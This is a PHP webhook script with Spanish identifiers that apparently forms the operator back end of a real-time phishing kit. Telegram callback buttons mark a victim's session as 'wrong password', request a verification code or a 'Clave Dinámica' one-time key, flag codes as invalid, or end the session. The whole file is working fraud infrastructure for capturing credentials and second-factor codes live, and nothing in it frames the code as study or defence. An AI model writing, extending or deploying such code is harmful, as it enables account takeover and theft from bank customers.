<?php
require_once __DIR__ . '/config.php';

header('Content-Type: application/json; charset=utf-8');

$raw = @file_get_contents('php://input');
$update = json_decode((string)$raw, true);

if (!is_array($update)) {
    echo json_encode(['ok' => true]);
    exit;
}

if (isset($update['callback_query']) && is_array($update['callback_query'])) {
    $cq = $update['callback_query'];
    $cbId = (string)($cq['id'] ?? '');
    $data = (string)($cq['data'] ?? '');
    $msgIdActual = isset($cq['message']['message_id']) ? (int)$cq['message']['message_id'] : 0;
    $chatIdActual = isset($cq['message']['chat']['id']) ? (string)$cq['message']['chat']['id'] : CHAT_ID;

    $partes = explode('|', $data, 3);
    $prefijo = trim((string)($partes[0] ?? ''));
    $accion = trim((string)($partes[1] ?? ''));
    $sid = limpiarId((string)($partes[2] ?? ''));

    if ($prefijo !== 'act') {
        $accion = $prefijo;
        $sid = limpiarId((string)($partes[1] ?? ''));
    }

    $sesiones = cargarSesiones();

    if ($sid === '' || !isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
        responderCallbackTelegram($cbId, 'Sesión no encontrada', false);
        echo json_encode(['ok' => true]);
        exit;
    }

    $s =& $sesiones[$sid];
    if ($msgIdActual > 0) {
        $s['message_id'] = $msgIdActual;
    }
    if ($chatIdActual !== '') {
        $s['chat_id'] = $chatIdActual;
    }

    $respuestaBot = 'Acción aplicada';

    switch ($accion) {
        case 'pass_err':
            $s['destino'] = 'index_err';
            $s['error'] = true;
            $s['estado'] = '🔑 Clave errónea';
            $respuestaBot = 'Clave errónea enviada';
            break;

        case 'codigo':
            $s['destino'] = 'codigo';
            $s['error'] = false;
            $s['estado'] = '🔢 Solicitando código';
            $respuestaBot = 'Enviando a página de código';
            break;

        case 'codigo_err':
            $s['destino'] = 'codigo_err';
            $s['error'] = true;
            $s['estado'] = '❌ Código inválido';
            $respuestaBot = 'Marcado código inválido';
            break;

        case 'clave_din':
            $s['destino'] = 'clave_dinamica';
            $s['error'] = false;
            $s['estado'] = '🔐 Solicitando clave dinámica';
            $respuestaBot = 'Enviando a Clave Dinámica';
            break;

        case 'clave_din_err':
            $s['destino'] = 'clave_dinamica_err';
            $s['error'] = true;
            $s['estado'] = '⚠️ Error clave dinámica';
            $respuestaBot = 'Marcado error de clave dinámica';
            break;

        case 'ok':
            $s['destino'] = 'finalizado';
            $s['error'] = false;
            $s['estado'] = '✅ Finalizado / OK';
            $respuestaBot = 'Marcado como finalizado';
            break;

        default:
            $respuestaBot = 'Acción no reconocida';
            break;
    }

    $s['ultimo_cambio'] = time();
    actualizarTarjetaTelegram($sid, $s, false);
    guardarSesiones($sesiones);
    responderCallbackTelegram($cbId, $respuestaBot, false);
}

echo json_encode(['ok' => true]);